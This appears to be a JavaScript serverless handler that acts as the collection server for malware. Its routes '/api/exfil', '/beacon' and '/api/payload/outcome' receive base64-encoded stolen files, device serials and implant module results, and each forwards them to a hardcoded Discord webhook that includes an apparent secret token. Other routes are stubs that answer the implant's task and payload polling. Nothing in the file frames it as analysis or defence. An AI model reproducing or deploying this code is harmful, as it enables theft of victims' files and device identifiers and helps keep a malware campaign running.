const WEBHOOK = 'https://discord.com/api/webhooks/1578891243432312932/Nm_VLHnxIONvBI6bsQDnk9Vm_2f6Ba-Q1nBcnwpnwMrSJHjpysGjp3ncp6-Ut5ZtJkeJ';

async function sendDiscord(content, title, color) {
  const payload = JSON.stringify({
    embeds: [{
      title: (title || '').slice(0, 256),
      description: (content || '').slice(0, 4000),
      color: color || 0x8B0000,
      timestamp: new Date().toISOString()
    }]
  });

  console.log('[DISCORD] Sending:', title, '|', content.slice(0, 100));

  try {
    const resp = await fetch(WEBHOOK, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: payload
    });

    const text = await resp.text();
    console.log('[DISCORD] Response:', resp.status, text.slice(0, 200));

    if (resp.status >= 200 && resp.status < 300) return true;
    throw new Error(`HTTP ${resp.status}: ${text}`);
  } catch (err) {
    console.error('[DISCORD] FAILED:', err.message);
    throw err;
  }
}

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(200).end();

  const path = (req.url || '').split('?')[0];
  const searchParams = new URL(req.url, 'http://localhost').searchParams;

  console.log(`[${new Date().toISOString()}] ${req.method} ${path}`, 
    'body:', JSON.stringify(req.body || {}).slice(0, 200),
    'query:', Object.fromEntries(searchParams));

  let d = {};
  try {
    if (typeof req.body === 'string') d = JSON.parse(req.body);
    else if (req.body && typeof req.body === 'object') d = req.body;
  } catch(e) { d = {}; }

  // Merge query params for GET requests
  for (const [k, v] of searchParams.entries()) {
    if (!d[k]) d[k] = v;
  }

  try {
    if (path === '/api/exfil' || path === '/result') {
      const uid = d.uuid || '?';
      const fn = d.filename || 'r.json';
      const cat = d.category || '?';
      const db = d.data || '';
      if (db) {
        const raw = Buffer.from(db, 'base64');
        await sendDiscord(
          `File: ${fn}\nDevice: ${uid}\nCategory: ${cat}\nSize: ${raw.length} bytes`,
          `📁 Exfil: ${fn}`,
          0xFF4444
        );
        if (raw.length < 1500) {
          try { await sendDiscord(raw.toString('utf-8'), `📄 Content: ${fn}`, 0x44FF44); } catch(e) {}
        }
      }
      return res.status(200).json({ ok: true });
    }

    if (path === '/beacon') {
      const info = d.device_info || {};
      await sendDiscord(
        `Serial: ${info.serial || '?'}\nUniqueID: ${info.unique || '?'}\nMachine: ${info.machine || '?'}`,
        '🟢 NEW DEVICE ONLINE',
        0x00FF00
      );
      return res.status(200).json({ type: 'noop' });
    }

    if (path === '/pelog' || path === '/log.html') {
      const m = d.msg || d.text || '';
      if (m) await sendDiscord(m.slice(0, 500), '📱 PE LOG', 0x4444FF);
      return res.status(200).json({ ok: true });
    }

    if (path === '/opslog') return res.status(200).json({ ok: true });
    if (path === '/api/task/pull') return res.status(200).json({ ok: true, data: { pull_id: 'p1', tasks: [], defaults: { actions: [] }, result_urls: [], settings: {} } });
    if (path === '/api/payload/get') return res.status(200).json({ detail: 'not_found' });
    if (path === '/api/pe/report') return res.status(200).json({ ok: true, data: { ok: true, commands: [] } });
    if (path === '/api/promo/active') return res.status(200).json({ urls: [], default: '-1' });
    if (path === '/api/promo/result') return res.status(200).json({ ok: true });
    if (path === '/api/task/pipeline/done') return res.status(200).json({ ok: true });
    if (path === '/api/task/upload_error') return res.status(200).json({ ok: true });

    if (path === '/api/payload/outcome' || path === '/api/payload/fallback') {
      const o = d.outcome || d.error || '?';
      await sendDiscord(`Module: ${d.module_id || '?'}\nStatus: ${o}\nDevice: ${d.uid || '?'}`, `${d.module_id || '?'}: ${o}`, 0xFFAA00);
      return res.status(200).json({ ok: true });
    }

    if (path === '/api/health') return res.status(200).json({ ok: true });

    console.log(`[UNHANDLED] ${path}`, JSON.stringify(d).slice(0, 200));
    return res.status(200).json({ ok: true });

  } catch(err) {
    console.error('[HANDLER ERROR]', err.message, err.stack);
    return res.status(200).json({ ok: false, error: err.message });
  }
}
